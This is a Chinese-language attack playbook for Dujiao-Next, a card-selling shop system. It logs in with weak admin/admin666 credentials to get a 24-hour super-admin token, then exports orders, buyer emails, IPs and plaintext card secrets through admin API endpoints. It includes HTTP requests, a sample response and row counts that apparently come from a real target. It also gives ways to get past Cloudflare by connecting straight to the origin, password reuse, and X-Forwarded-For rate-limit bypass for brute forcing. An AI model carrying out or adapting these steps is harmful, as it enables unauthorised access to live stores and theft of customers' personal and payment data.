# Dujiao-Next 后台弱凭据 admin/admin666 → 24h 超管 JWT → /api/v1/admin/* 全库导出

## 前置条件
- 目标为 Dujiao-Next（Go+Vue3 发卡系统），后台 API 前缀 /api/v1/admin/*。
- 弱凭据验证 admin/admin666（无 2FA，requires_totp=false）。
- Cloudflare 在前导致限速/522 时，用 --resolve 源站直连绕过（SNI 保持原 vhost）。

## 复现步骤

### 1. 登录拿 24h 超管 JWT
```
POST /api/v1/admin/login HTTP/1.1
Host: <vhost>.<target>
Content-Type: application/json

{"username":"admin","password":"admin666"}
```
判据：200，status_code=0，data.token 为 24h 超管 JWT，requires_totp=false。
示例响应：
```json
{"status_code":0,"msg":"success","data":{"expires_at":"2026-11-15T02:43:28+08:00","requires_totp":false,"token":"<REDACTED>.."}}
```

### 2. Bearer 分页拉表（page_size=200，超过时翻页）
```
GET /api/v1/admin/orders?page=1&page_size=200 HTTP/1.1
Authorization: Bearer <token>
```
可导表（实测行数，随业务增长）：
- orders：127 行（order_no/guest_email/status/online_paid_amount/client_ip；51 独立买家邮箱，实付合计 1774.80，状态 canceled 116 / paid 4 / completed 6 / refunded 1）
- payments：143 行
- card-secrets：118 行（secret 字段明文；used 112 / available 1 / reserved 5）
- products：400 行（2 页）
- users：3 行
- categories：3
- payment-channels：3
- settings：全量 JSON

### 3. 落盘与校验
导出 CSV + JSON，并生成 checksums.md5（如 orders_export.csv md5 a2c337696e29bcf61359b243dee20ee1）。

## 失败常见原因
- 域名走 CF 报 522/限速：改 curl --resolve <vhost>:443:<源站IP> 直连。
- 某个 vhost 直连 000（源站拒绝该 SNI）：换同库其它 vhost（多 vhost 同库：faka/admin/usdt 共用后端，数据延续）。
- 拉表非 200：确认 Bearer 头、token 是否过期（24h）、page_size 是否超上限。
- 密码已改：同源多面板口令复用尝试，或走 XFF 限流绕过爆破（见条目 dujiao-next-xff-ratelimit-bypass-brute-admin666）。